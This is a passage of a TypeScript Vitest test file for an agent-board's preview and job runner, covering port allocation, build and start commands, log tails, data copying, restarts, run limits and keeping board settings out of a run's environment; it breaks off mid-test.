import { spawn } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import { eq } from 'drizzle-orm'
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest'

import type { RunConfigInput } from '#/lib/runs'
import type { MyGhPr } from './git'
import type { PreviewRunner, Proc } from './runs'

// The db module opens SQLite at import; point it at a throwaway directory before anything loads it.
const tmp = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), 'agent-board-test-')))
process.env.DATA_DIR = path.join(tmp, 'data')

// gh answers from fixtures: what the PR queue finds, and whether a PR that left it was merged.
let found: MyGhPr[] = []
vi.mock('./git', async (original) => ({
  ...(await original<typeof import('./git')>()),
  listMyPrs: async () => found,
  currentGithubLogin: async () => 'enrique',
  prMerged: async () => false,
}))

let runs: typeof import('./runs')
let rc: typeof import('./runConfig')
let features: typeof import('./features')
let dbm: typeof import('#/db')
let projectId: number

// --- repos on disk: main checkouts, and worktrees next to them ---

const code = path.join(tmp, 'code')
interface RepoOnDisk {
  id: number
  main: string
  name: string
}

function addRepo(name: string, project = projectId, opts: { githubRepo?: string } = {}): RepoOnDisk {
  const main = path.join(code, name)
  fs.mkdirSync(path.join(main, '.git'), { recursive: true })
  const id = dbm.db
    .insert(dbm.schema.repos)
    .values({ projectId: project, name, repoPath: main, githubRepo: opts.githubRepo ?? null })
    .returning()
    .get().id
  return { id, main, name }
}

let wtCount = 0
/** A worktree of the repo next to its main checkout, with what a run of it reads. */
function worktree(repo: RepoOnDisk, files: Record<string, string> = {}) {
  const dir = path.join(code, `${repo.name}-wt${++wtCount}`)
  fs.mkdirSync(dir, { recursive: true })
  fs.writeFileSync(
    path.join(dir, '.git'),
    `gitdir: ${path.join(repo.main, '.git', 'worktrees', path.basename(dir))}\n`,
  )
  for (const [file, text] of Object.entries(files)) fs.writeFileSync(path.join(dir, file), text)
  return dir
}

// --- the fake runner: every process is a promise the test controls ---

type Behaviour = 'answer' | 'run' | 'silent' | number

class FakeRunner implements PreviewRunner {
  calls: {
    command: string
    args: string[]
    cwd: string
    env: NodeJS.ProcessEnv
    pid: number
    shell: boolean
    log: string
  }[] = []
  /** Exit code per install or build command; 'hang' keeps it running. */
  codes: Record<string, number | 'hang'> = {}
  /** What a start command does: answer on its PORT (a preview), run on (a job), stay silent or exit. */
  starts: Record<string, Behaviour> = {}
  busy = new Set<number>()
  up = new Set<string>()
  killed: number[] = []
  asked: string[] = []
  private exits = new Map<number, (code: number | null) => void>()
  private urls = new Map<number, string>()
  private pid = 5000

  spawn(
    command: string,
    args: string[],
    opts: { cwd: string; env: NodeJS.ProcessEnv; log: string; shell?: boolean },
  ): Proc {
    const pid = ++this.pid
    this.calls.push({ command, args, cwd: opts.cwd, env: opts.env, pid, shell: !!opts.shell, log: opts.log })
    fs.appendFileSync(opts.log, `${command} line 1\n${command} line 2\n`)
    const exited = new Promise<number | null>((resolve) => this.exits.set(pid, resolve))
    if (path.basename(opts.log) === 'server.log') {
      const what = this.starts[command] ?? (opts.env.PORT ? 'answer' : 'run')
      if (what === 'answer') {
        const url = `http://127.0.0.1:${opts.env.PORT}`
        this.up.add(url)
        this.urls.set(pid, url)
      } else if (typeof what === 'number') setTimeout(() => this.exits.get(pid)!(what), 0)
    } else {
      const code = this.codes[command] ?? 0
      if (code !== 'hang') setTimeout(() => this.exits.get(pid)!(code), 0)
    }
    return { pid, exited }
  }
  /** The process exits by itself, as a job that crashed. */
  exit(pid: number, code: number) {
    this.exits.get(pid)?.(code)
  }
  async killTree(pid: number) {
    this.killTreeSync(pid)
  }
  killTreeSync(pid: number) {
    this.killed.push(pid)
    const url = this.urls.get(pid)
    if (url) this.up.delete(url)
    this.exits.get(pid)?.(null)
  }
  async isFree(port: number) {
    return !this.busy.has(port)
  }
  async listening(port: number) {
    return [`127.0.0.1:${port}`]
  }
  async answers(url: string) {
    this.asked.push(url)
    const base = /^http:\/\/127\.0\.0\.1:\d+/.exec(url)![0]
    return this.up.has(base)
  }
  async copyData(dest: string) {
    fs.mkdirSync(dest, { recursive: true })
    fs.writeFileSync(path.join(dest, 'board.db'), 'a copy')
  }
}

let fake: FakeRunner
function useFake() {
  fake = new FakeRunner()
  runs.setPreviewRunner(fake)
  return fake
}

beforeAll(async () => {
  runs = await import('./runs')
  rc = await import('./runConfig')
  features = await import('./features')
  dbm = await import('#/db')
  projectId = dbm.db.insert(dbm.schema.projects).values({ name: 'shop' }).returning().get().id
})

afterEach(async () => {
  // Nothing outlives a test: stop whatever it left running, and the limit goes back to its default.
  for (const r of runs.activeRuns()) await runs.stopRun(r.workspaceId, r.runId, 'test over', 'test')
  runs.setPreviewRunner(null)
  dbm.db.delete(dbm.schema.settings).where(eq(dbm.schema.settings.key, 'previewLimit')).run()
})

const setLimit = (n: number) =>
  dbm.db
    .insert(dbm.schema.settings)
    .values({ key: 'previewLimit', value: n })
    .onConflictDoUpdate({ target: dbm.schema.settings.key, set: { value: n } })
    .run()

const run = (repo: RepoOnDisk, over: Partial<RunConfigInput> & { name: string }) =>
  rc.createRunConfig(
    repo.id,
    {
      type: 'preview',
      install: '',
      build: '',
      start: 'node server.js',
      env: {},
      port: null,
      copyData: false,
      ...over,
    },
    'enrique',
  )

/** A ticket in progress in `repo` with a workspace on a fresh worktree of it. */
function ticketIn(
  repo: RepoOnDisk,
  over: { branch?: string; files?: Record<string, string>; project?: number } = {},
) {
  const t = features.createTicket(
    over.project ?? projectId,
    { title: 'run me', status: 'in_progress', repoId: repo.id, branch: over.branch ?? '' },
    'claude',
  )
  const dir = worktree(repo, over.files)
  const ws = features.addWorkspace(t.id, { name: 'wt', branch: over.branch ?? 'feat', path: dir }, 'claude')
  return { t, ws, dir }
}

const state = (wsId: number, runId: number) => runs.runState(wsId, runId)
const status = (wsId: number, runId: number) => state(wsId, runId)?.status
const wsRow = (id: number) =>
  dbm.db.select().from(dbm.schema.workspaces).where(eq(dbm.schema.workspaces.id, id)).get()!

async function running(wsId: number, runId: number) {
  runs.startRun(wsId, runId, 'claude')
  await vi.waitFor(() => expect(status(wsId, runId)).toBe('running'))
  return state(wsId, runId)!
}

async function call(method: string, pathname: string, body?: unknown, as: 'human' | 'agent' = 'human') {
  const { api } = await import('./api')
  const { api: guard } = await import('./http')
  const handle = guard(({ request, actor }: { request: Request; actor: string }) =>
    api.handle(request, actor),
  )
  const request = new Request(`http://localhost${pathname}`, {
    method,
    headers: {
      accept: 'application/json, text/event-stream',
      ...(body === undefined ? {} : { 'content-type': 'application/json' }),
      ...(as === 'agent' ? { authorization: 'Bearer token-of-test' } : {}),
    },
    body: body === undefined ? undefined : JSON.stringify(body),
  })
  return handle({ request, actor: as === 'agent' ? 'claude' : 'enrique' })
}
async function tool(name: string, args: Record<string, unknown>) {
  const res = await call(
    'POST',
    '/api/mcp',
    { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } },
    'agent',
  )
  const { result } = (await res.json()) as { result: { isError?: boolean; content: { text: string }[] } }
  return { error: !!result.isError, text: result.content[0]!.text }
}

describe('a log that has grown past what a string holds', () => {
  it('its tail is its last lines, and its full log is served whatever its size', async () => {
    useFake()
    const repo = addRepo('long-log')
    const job = run(repo, { name: 'Job', type: 'job' })
    const a = ticketIn(repo)
    runs.startRun(a.ws.id, job.id, 'claude')
    await vi.waitFor(() => expect(status(a.ws.id, job.id)).toBe('running'), { timeout: 30000 })
    const file = state(a.ws.id, job.id)!.logs.server
    // 600 MB: the file is sparse (its middle is never written), and the last lines are written at its end.
    const size = 600 * 1024 * 1024
    fs.truncateSync(file, size)
    const written = `${'a line\n'.repeat(40)}the line before\nthe newest line\n`
    fs.appendFileSync(file, written)
    try {
      expect(state(a.ws.id, job.id)!.tail.slice(-2)).toEqual(['the line before', 'the newest line'])
      expect(state(a.ws.id, job.id)!.tail).toHaveLength(30)
      const stream = runs.runLog(a.ws.id, job.id, 'server').getReader()
      let bytes = 0
      for (let chunk = await stream.read(); !chunk.done; chunk = await stream.read())
        bytes += chunk.value.byteLength
      expect(bytes).toBe(size + written.length)
    } finally {
      fs.rmSync(file)
    }
  }, 120000)

  it('a log the run has not written yet is "no log yet"', async () => {
    useFake()
    const repo = addRepo('no-log-yet')
    const web = run(repo, { name: 'Web' })
    const a = ticketIn(repo)
    runs.startRun(a.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(a.ws.id, web.id)).toBe('running'), { timeout: 30000 })
    // No install or build step: the build log is never written.
    expect(() => runs.runLog(a.ws.id, web.id, 'build')).toThrow('no build log yet')
    // Nor is it named as one that can be read, until it is there.
    expect(runs.runState(a.ws.id, web.id)!.written).not.toContain('build')
    const { logs } = runs.runState(a.ws.id, web.id)!
    fs.mkdirSync(path.dirname(logs.build), { recursive: true })
    fs.writeFileSync(logs.build, '> make\n')
    expect(runs.runState(a.ws.id, web.id)!.written).toContain('build')
  })
})

describe('the logs of two runs that copy the live data into one worktree', () => {
  it("each run's log is its own after the other copies the live data from the same worktree", async () => {
    useFake()
    const repo = addRepo('copy-logs')
    const alpha = run(repo, {
      name: 'Alpha',
      type: 'job',
      copyData: true,
      build: 'alpha-build',
      start: 'alpha-server',
    })
    const beta = run(repo, {
      name: 'Beta',
      type: 'job',
      copyData: true,
      build: 'beta-build',
      start: 'beta-server',
    })
    const a = ticketIn(repo)
    runs.startRun(a.ws.id, alpha.id, 'claude')
    await vi.waitFor(() => expect(status(a.ws.id, alpha.id)).toBe('running'), { timeout: 30000 })
    await runs.stopRun(a.ws.id, alpha.id, 'make room', 'enrique')
    runs.startRun(a.ws.id, beta.id, 'claude')
    await vi.waitFor(() => expect(status(a.ws.id, beta.id)).toBe('running'), { timeout: 30000 })
    expect(status(a.ws.id, alpha.id)).toBe('stopped')
    const text = async (name: 'build' | 'server') => new Response(runs.runLog(a.ws.id, alpha.id, name)).text()
    expect(await text('build')).toContain('alpha-build line 1')
    expect(await text('build')).not.toContain('beta-build')
    expect(await text('server')).toContain('alpha-server line 1')
    expect(await text('server')).not.toContain('beta-server')
  }, 120000)
})

describe('a restart while the live data is being copied', () => {
  it('the next start waits for the copy the stopped one is still making, before it clears the folder', async () => {
    useFake()
    const repo = addRepo('copy-restart')
    const web = run(repo, { name: 'Web', type: 'job', copyData: true, start: 'web-server' })
    const a = ticketIn(repo)
    // A copy that takes a while: it is still writing into the folder when the run is restarted.
    const copies: string[] = []
    let release = () => {}
    const gate = new Promise<void>((resolve) => (release = resolve))
    fake.copyData = async (dest: string) => {
      copies.push(dest)
      await gate
      fs.mkdirSync(dest, { recursive: true })
      fs.writeFileSync(path.join(dest, 'board.db'), 'a copy')
    }
    runs.startRun(a.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(copies).toHaveLength(1), { timeout: 30000 })
    await runs.restartRun(a.ws.id, web.id, 'enrique')
    await new Promise((r) => setTimeout(r, 200))
    // The second start has not begun its copy: the first one still writes into the folder it would clear.
    expect(copies).toHaveLength(1)
    release()
    await vi.waitFor(() => expect(['running', 'failed']).toContain(status(a.ws.id, web.id)), {
      timeout: 30000,
    })
    expect(state(a.ws.id, web.id)!.reason ?? null).toBeNull()
    expect(status(a.ws.id, web.id)).toBe('running')
  }, 120000)
})

describe('two previews of one workspace', () => {
  it('stopping one keeps the link of the other, which still runs; the last one stopped clears it', async () => {
    useFake()
    const repo = addRepo('two-previews')
    const site = run(repo, { name: 'Site' })
    const docs = run(repo, { name: 'Docs' })
    const a = ticketIn(repo)
    const up = await running(a.ws.id, site.id)
    const second = await running(a.ws.id, docs.id)
    // The workspace's link is the one that came up last.
    expect(wsRow(a.ws.id).previewUrl).toBe(second.url)
    await runs.stopRun(a.ws.id, docs.id, 'stop docs', 'enrique')
    expect(status(a.ws.id, site.id)).toBe('running')
    expect(wsRow(a.ws.id).previewUrl).toBe(up.url)
    await runs.stopRun(a.ws.id, site.id, 'stop site', 'enrique')
    expect(wsRow(a.ws.id).previewUrl).toBe('')
  })
})

describe('a configured run', () => {
  it('runs exactly its commands through the shell in the worktree, with its env and its port', async () => {
    useFake()
    const repo = addRepo('api')
    const web = run(repo, {
      name: 'Web',
      install: 'npm ci',
      build: 'npm run build',
      start: 'npm start -- --port {port}',
      env: { API_URL: 'http://127.0.0.1:{port}/api', MODE: 'preview' },
      healthPath: '/health',
    })
    const { ws, dir } = ticketIn(repo, { files: { 'package-lock.json': '{}' } })
    const started = runs.startRun(ws.id, web.id, 'claude')
    expect(started).toMatchObject({ status: 'building', runName: 'Web', runType: 'preview', path: dir })
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('running'))
    const s = state(ws.id, web.id)!
    const port = s.port!
    expect(port).toBeGreaterThanOrEqual(47101)
    expect(fake.calls.map((c) => c.command)).toEqual([
      'npm ci',
      'npm run build',
      `npm start -- --port ${port}`,
    ])
    expect(fake.calls.every((c) => c.cwd === dir && c.shell)).toBe(true)
    const start = fake.calls[2]!
    expect(start.env).toMatchObject({
      API_URL: `http://127.0.0.1:${port}/api`,
      MODE: 'preview',
      PORT: String(port),
      HOST: '127.0.0.1',
      PREVIEW_PARENT_PID: String(process.pid),
    })
    // The board's watchdog goes with whatever Node it starts; no copy of the data, so no DATA_DIR.
    expect(start.env.NODE_OPTIONS).toMatch(/--import=data:text\/javascript,/)
    expect(start.env).not.toHaveProperty('DATA_DIR')
    // Its health path is what is asked; its link is the server's root.
    expect(fake.asked).toContain(`http://127.0.0.1:${port}/health`)
    expect(s.url).toBe(`http://127.0.0.1:${port}`)
    expect(wsRow(ws.id).previewUrl).toBe(s.url)
    // Its logs are in the worktree, kept out of git.
    expect(s.logs.server).toBe(path.join(dir, 'data', 'runs', 'web', 'logs', 'server.log'))
    expect(fs.readFileSync(path.join(dir, 'data', 'runs', '.gitignore'), 'utf8')).toBe('*\n')
  })

  it('skips an empty install or build, and installs again only when the lockfile changed', async () => {
    useFake()
    const repo = addRepo('py')
    const worker = run(repo, {
      name: 'Worker',
      type: 'job',
      install: 'pip install -r requirements.txt',
      start: 'python worker.py',
      healthPath: '',
    })
    const bare = run(repo, { name: 'Bare', type: 'job', start: 'python other.py', healthPath: '' })
    const { ws, dir } = ticketIn(repo, { files: { 'requirements.txt': 'flask\n' } })
    await running(ws.id, bare.id)
    expect(fake.calls.map((c) => c.command)).toEqual(['python other.py'])

    await running(ws.id, worker.id)
    expect(fake.calls.map((c) => c.command).slice(1)).toEqual([
      'pip install -r requirements.txt',
      'python worker.py',
    ])
    await runs.stopRun(ws.id, worker.id, 'again', 'enrique')
    await running(ws.id, worker.id)
    // The lockfile did not change: no install this time.
    expect(fake.calls.map((c) => c.command).slice(3)).toEqual(['python worker.py'])
    await runs.stopRun(ws.id, worker.id, 'again', 'enrique')
    fs.writeFileSync(path.join(dir, 'requirements.txt'), 'flask\nredis\n')
    await running(ws.id, worker.id)
    expect(fake.calls.map((c) => c.command).slice(4)).toEqual([
      'pip install -r requirements.txt',
      'python worker.py',
    ])
  })

  it("does not pass the desktop app's Electron-as-Node setting on, so an Electron run starts Electron", async () => {
    useFake()
    const repo = addRepo('electron')
    const app = run(repo, {
      name: 'Electron app',
      type: 'job',
      start: 'electron --no-sandbox .',
      healthPath: '',
    })
    const { ws } = ticketIn(repo)
    // The desktop app starts the board with this set, and the board's children would inherit it.
    const saved = process.env.ELECTRON_RUN_AS_NODE
    process.env.ELECTRON_RUN_AS_NODE = '1'
    try {
      await running(ws.id, app.id)
      expect(fake.calls.at(-1)!.command).toBe('electron --no-sandbox .')
      expect(fake.calls.at(-1)!.env).not.toHaveProperty('ELECTRON_RUN_AS_NODE')
    } finally {
      if (saved === undefined) delete process.env.ELECTRON_RUN_AS_NODE
      else process.env.ELECTRON_RUN_AS_NODE = saved
    }
  })

  it('a job gets no port nor link, and fails with its log when it exits by itself', async () => {
    useFake()
    const repo = addRepo('jobs')
    const worker = run(repo, { name: 'Queue worker', type: 'job', start: 'node worker.js', healthPath: '' })
    const { ws } = ticketIn(repo)
    features.setWorkspacePreview(ws.id, 'http://localhost:47188', 'claude')
    const s = await running(ws.id, worker.id)
    expect(s).toMatchObject({ runType: 'job', port: null, url: null })
    const start = fake.calls.at(-1)!
    expect(start.env).not.toHaveProperty('PORT')
    expect(start.env).not.toHaveProperty('HOST')
    // `node <file>` runs under the board's own Node with the watchdog, as the board's preview does.
    expect(start.command).toBe(process.execPath)
    expect(start.args).toEqual(['--import', expect.stringMatching(/^data:text\/javascript,/), 'worker.js'])
    // While it runs, its state carries what its log says lately.
    expect(state(ws.id, worker.id)!.tail).toEqual([
      `${process.execPath} line 1`,
      `${process.execPath} line 2`,
    ])
    expect(state(ws.id, worker.id)!.tailLog).toBe('server')

    fake.exit(start.pid, 3)
    await vi.waitFor(() => expect(status(ws.id, worker.id)).toBe('failed'))
    expect(state(ws.id, worker.id)).toMatchObject({
      reason: 'the job exited (exit 3)',
      tailLog: 'server',
      url: null,
      port: null,
    })
    expect(state(ws.id, worker.id)!.tail.at(-1)).toMatch(/line 2/)
    expect(wsRow(ws.id).previewUrl).toBe('http://localhost:47188')
  })

  it('fails with the build log when a step fails, and with the server log when a preview does not answer', async () => {
    useFake()
    const repo = addRepo('broken')
    const web = run(repo, { name: 'Web', build: 'make', healthPath: '/' })
    const { ws } = ticketIn(repo)
    fake.codes.make = 2
    runs.startRun(ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('failed'))
    expect(state(ws.id, web.id)).toMatchObject({
      reason: 'make failed (exit 2)',
      tailLog: 'build',
      port: null,
    })
    expect(state(ws.id, web.id)!.tail).toEqual(['> make', 'make line 1', 'make line 2'])
    expect(await new Response(runs.runLog(ws.id, web.id, 'build')).text()).toContain('make line 2')
  })
})

describe('ports', () => {
  it('two starts at once take two ports; a stopped one frees its port for the next', async () => {
    useFake()
    const repo = addRepo('ports')
    const web = run(repo, { name: 'Web' })
    const [a, b, c] = [ticketIn(repo), ticketIn(repo), ticketIn(repo)]
    runs.startRun(a.ws.id, web.id, 'claude')
    runs.startRun(b.ws.id, web.id, 'claude')
    await vi.waitFor(() =>
      expect([status(a.ws.id, web.id), status(b.ws.id, web.id)]).toEqual(['running', 'running']),
    )
    expect([state(a.ws.id, web.id)!.port, state(b.ws.id, web.id)!.port].sort()).toEqual([47101, 47102])
    const first = state(a.ws.id, web.id)!.port
    await runs.stopRun(a.ws.id, web.id, 'make room', 'enrique')
    expect(state(a.ws.id, web.id)!.port).toBeNull()
    expect((await running(c.ws.id, web.id)).port).toBe(first)
  })

  it('a fixed port is taken as it is, or the start fails saying it is in use', async () => {
    useFake()
    const repo = addRepo('fixed')
    const web = run(repo, { name: 'Web', port: 47150 })
    const a = ticketIn(repo)
    expect((await running(a.ws.id, web.id)).port).toBe(47150)
    const b = ticketIn(repo)
    runs.startRun(b.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(b.ws.id, web.id)).toBe('failed'))
    expect(state(b.ws.id, web.id)!.reason).toBe('port 47150 is in use')
    await runs.stopRun(a.ws.id, web.id, 'free it', 'enrique')
    fake.busy.add(47150)
    runs.startRun(b.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(b.ws.id, web.id)).toBe('failed'))
    expect(state(b.ws.id, web.id)!.reason).toBe('port 47150 is in use')
  })

  it('no free port: the start fails saying so', async () => {
    useFake()
    for (let port = 47101; port <= 47199; port++) fake.busy.add(port)
    const repo = addRepo('full')
    const web = run(repo, { name: 'Web' })
    const { ws } = ticketIn(repo)
    runs.startRun(ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('failed'))
    expect(state(ws.id, web.id)!.reason).toBe('no free port between 47101 and 47199')
  })
})

describe('a restart of a fixed port with real processes', () => {
  // A fixed port must be in the preview range: it is widened to the ports these servers listen on, and put back after them.
  let range: { from: number; to: number }
  beforeAll(async () => {
    const { RUN_PORTS } = await import('#/lib/runs')
    range = { ...RUN_PORTS }
    Object.assign(RUN_PORTS, { from: 49020, to: 49039 })
  })
  afterAll(async () => {
    const { RUN_PORTS } = await import('#/lib/runs')
    Object.assign(RUN_PORTS, range)
  })

  it('brings the preview back on its port each time: the server it stopped is gone before the next one takes the port', async () => {
    // The real runner: a server that holds memory takes a while to die after SIGKILL, and its port with it.
    runs.setPreviewRunner(null)
    const server = path.join(tmp, 'holder.mjs')
    fs.writeFileSync(
      server,
      `import http from 'node:http'
const hold = Buffer.alloc(Number(process.env.HOLD_MB) * 1048576, 1)
http.createServer((q, s) => s.end('ok ' + hold.length)).listen(+process.env.PORT, '127.0.0.1')\n`,
    )
    const repo = addRepo('restart-port')
    const web = run(repo, { name: 'Web', port: 49021, start: `node ${server}`, env: { HOLD_MB: '200' } })
    const a = ticketIn(repo)
    runs.startRun(a.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(a.ws.id, web.id)).toBe('running'), { timeout: 30000 })
    for (let i = 0; i < 6; i++) {
      await runs.restartRun(a.ws.id, web.id, 'enrique')
      await vi.waitFor(() => expect(['running', 'failed']).toContain(status(a.ws.id, web.id)), {
        timeout: 30000,
      })
      expect(state(a.ws.id, web.id)!.reason ?? null).toBeNull()
      expect(status(a.ws.id, web.id)).toBe('running')
      expect(state(a.ws.id, web.id)!.port).toBe(49021)
    }
  }, 180000)

  it('a start right after a failed one finds the port its failed server still holds free, once that server is gone', async () => {
    runs.setPreviewRunner(null)
    // The first start binds beyond loopback (a failure the board stops by killing it), the next ones stay on loopback.
    const flag = path.join(tmp, 'bind-wide-once')
    const server = path.join(tmp, 'wide-once.mjs')
    fs.writeFileSync(flag, '')
    fs.writeFileSync(
      server,
      `import http from 'node:http'
import fs from 'node:fs'
const hold = Buffer.alloc(Number(process.env.HOLD_MB) * 1048576, 1)
const wide = fs.existsSync(${JSON.stringify(flag)})
if (wide) fs.rmSync(${JSON.stringify(flag)})
http.createServer((q, s) => s.end('ok ' + hold.length)).listen(+process.env.PORT, wide ? '0.0.0.0' : '127.0.0.1')\n`,
    )
    const repo = addRepo('dying-port')
    const web = run(repo, { name: 'Web', port: 49023, start: `node ${server}`, env: { HOLD_MB: '200' } })
    const a = ticketIn(repo)
    runs.startRun(a.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(a.ws.id, web.id)).toBe('failed'), { timeout: 30000 })
    expect(state(a.ws.id, web.id)!.reason).toMatch(/listens beyond this machine/)
    runs.startRun(a.ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(['running', 'failed']).toContain(status(a.ws.id, web.id)), {
      timeout: 30000,
    })
    expect(state(a.ws.id, web.id)!.reason ?? null).toBeNull()
    expect(status(a.ws.id, web.id)).toBe('running')
  }, 120000)
})

describe('the port of a server that is being killed', () => {
  it('a preview whose server never answers fails with that reason, not as exited, while the kill runs', async () => {
    const f = useFake()
    f.answers = async () => false
    const repo = addRepo('never-answers')
    const web = run(repo, { name: 'Web', port: 47161 })
    const { ws } = ticketIn(repo)
    vi.useFakeTimers({ toFake: ['setTimeout', 'Date'] })
    try {
      runs.startRun(ws.id, web.id, 'claude')
      await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('starting'), { timeout: 30000 })
      await vi.advanceTimersByTimeAsync(100_000)
    } finally {
      vi.useRealTimers()
    }
    expect(status(ws.id, web.id)).toBe('failed')
    expect(state(ws.id, web.id)!.reason).toBe('the server did not answer within 90s')
    expect(f.killed).toContain(f.calls.at(-1)!.pid)
  })

  it('a start while a stop is still killing the server waits until its port is free', async () => {
    const f = useFake()
    const repo = addRepo('stop-then-start')
    const web = run(repo, { name: 'Web', port: 47162 })
    const { ws } = ticketIn(repo)
    await running(ws.id, web.id)
    const pid = f.calls.at(-1)!.pid
    // The server holds its port until the test lets it go, as one still dying does.
    const killNow = f.killTree.bind(f)
    let gone = () => {}
    f.killTree = (p) => {
      if (p !== pid) return killNow(p)
      return new Promise<void>((resolve) => {
        f.busy.add(47162)
        gone = () => {
          f.busy.delete(47162)
          f.killTreeSync(p)
          resolve()
        }
      })
    }
    const stopping = runs.stopRun(ws.id, web.id, 'stopped by the test', 'enrique')
    expect(status(ws.id, web.id)).toBe('stopped')
    runs.startRun(ws.id, web.id, 'enrique')
    await vi.waitFor(() => expect(['starting', 'failed']).toContain(status(ws.id, web.id)), {
      timeout: 30000,
    })
    expect(status(ws.id, web.id)).toBe('starting')
    gone()
    await stopping
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('running'), { timeout: 30000 })
    expect(state(ws.id, web.id)!.port).toBe(47162)
    expect(f.killed).toContain(pid)
  })
})

describe('what may start', () => {
  it('a preview and a job of one worktree run side by side; the same run twice from it is refused', async () => {
    useFake()
    const repo = addRepo('side')
    const web = run(repo, { name: 'Web' })
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const { t, ws, dir } = ticketIn(repo)
    await running(ws.id, web.id)
    await running(ws.id, worker.id)
    expect(() => runs.startRun(ws.id, web.id, 'claude')).toThrow(/already running/)
    const twin = features.addWorkspace(t.id, { name: 'twin', path: dir }, 'claude')
    expect(runs.cannotStartRun(twin.id, web.id)).toBe(
      `workspace ${ws.id} already runs a preview from ${dir} (Web)`,
    )
    expect(() => runs.startRun(twin.id, worker.id, 'claude')).toThrow(/already runs a job/)
  })

  it('any repo with a run may run it: what the checkout is does not matter', async () => {
    useFake()
    const repo = addRepo('python-service')
    const worker = run(repo, { name: 'Celery', type: 'job', start: 'celery -A app worker', healthPath: '' })
    const { ws } = ticketIn(repo, { files: { 'pyproject.toml': '[project]\nname = "svc"\n' } })
    expect(runs.cannotStartRun(ws.id, worker.id)).toBeNull()
    await running(ws.id, worker.id)
  })

  it("refuses the repo's main checkout, a run of another repo, and starts on a preview board", async () => {
    useFake()
    const repo = addRepo('guarded')
    const other = addRepo('elsewhere')
    const web = run(repo, { name: 'Web' })
    const foreign = run(other, { name: 'Web' })
    const t = features.createTicket(
      projectId,
      { title: 'at main', status: 'in_progress', repoId: repo.id },
      'claude',
    )
    const atMain = features.addWorkspace(t.id, { name: 'main', path: repo.main }, 'claude')
    expect(runs.cannotStartRun(atMain.id, web.id)).toMatch(/^that is the repo's main checkout/)
    const { ws } = ticketIn(repo)
    expect(runs.cannotStartRun(ws.id, foreign.id)).toMatch(/run of another repo/)
    const config = await import('./config')
    const dev = vi
      .spyOn(config, 'authMode')
      .mockReturnValue({ boardEnv: 'development', off: true, human: 'h' })
    try {
      expect(runs.cannotStartRun(ws.id, web.id)).toBe(
        'runs are started by the live board (or a test-mode one), not by a preview',
      )
    } finally {
      dev.mockRestore()
    }
    expect(fake.calls).toEqual([])
  })

  it("starts nothing for a run stopped while it was still clearing the last run's files, with no install or build", async () => {
    useFake()
    const repo = addRepo('stopped-early')
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const { ws } = ticketIn(repo)
    runs.startRun(ws.id, worker.id, 'claude')
    await runs.stopRun(ws.id, worker.id, 'changed my mind', 'enrique')
    // Let everything the start left behind finish: a server spawned now would be one nobody tracks.
    await new Promise((r) => setTimeout(r, 300))
    expect(fake.calls).toEqual([])
    expect(status(ws.id, worker.id)).toBe('stopped')
  })

  it('the preview limit counts jobs and building runs; a restart of a running one is allowed at it', async () => {
    useFake()
    setLimit(2)
    const repo = addRepo('limited')
    const web = run(repo, { name: 'Web', build: 'slow build' })
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    fake.codes['slow build'] = 'hang'
    const a = ticketIn(repo)
    await running(a.ws.id, worker.id)
    runs.startRun(a.ws.id, web.id, 'claude')
    expect(status(a.ws.id, web.id)).toBe('building')
    const b = ticketIn(repo)
    expect(() => runs.startRun(b.ws.id, worker.id, 'claude')).toThrow(
      '2 previews already run, at most 2 (the preview limit): stop one first',
    )
    expect((await runs.restartRun(a.ws.id, worker.id, 'enrique')).status).toBe('building')
    expect(runs.runsInUse()).toBe(2)
  })
})

describe('the environment of a run', () => {
  it("leaves the live board's own settings out unless the run sets them itself", async () => {
    const board = {
      BOARD_ENV: 'production',
      AUTH: 'on',
      DEV_HUMAN: 'enrique',
      TEST_HUMAN: 'enrique',
      PUBLIC_ORIGIN: 'https://devbox.example-tailnet.ts.net',
      TAILNET_HOST: 'devbox.example-tailnet.ts.net',
      S3_BUCKET: 'board',
      STORAGE: 's3',
      NITRO_PORT: '47100',
      NODE_ENV: 'production',
      DATA_DIR: '/live/data',
      BOARD_URL: 'http://localhost:47100',
    }
    for (const [key, value] of Object.entries(board)) vi.stubEnv(key, value)
    try {
      useFake()
      const repo = addRepo('clean-env')
      const web = run(repo, { name: 'Web', build: 'make', env: { BOARD_URL: 'http://127.0.0.1:{port}' } })
      const { ws } = ticketIn(repo)
      const s = await running(ws.id, web.id)
      for (const call of fake.calls)
        for (const key of Object.keys(board).filter((k) => k !== 'BOARD_URL' || call.command === 'make'))
          expect(call.env, `${call.command}: ${key}`).not.toHaveProperty(key)
      expect(fake.calls.at(-1)!.env.BOARD_URL).toBe(`http://127.0.0.1:${s.port}`)
      expect(fake.calls.at(-1)!.env.HOST).toBe('127.0.0.1')
    } finally {
      vi.unstubAllEnvs()
    }
  })

  it('builds and starts a preview of the board for the path the board proxies it at, and sets its loopback port last', async () => {
    vi.stubEnv('BOARD_PREVIEW_BASE', '/p/99/98/')
    try {
      useFake()
      const repo = addRepo('preview-base')
      const web = run(repo, { name: 'Web', build: 'make' })
      const { ws } = ticketIn(repo, { files: { 'package.json': '{ "name": "agent-board" }' } })
      const s = await running(ws.id, web.id)
      // Every step of the preview, the build and the start command, is given the base: Vite's base, the
      // router's basepath and Nitro's own routes and assets.
      for (const call of fake.calls) {
        expect(call.env.BOARD_PREVIEW_BASE, call.command).toBe(`/p/${ws.id}/${web.id}/`)
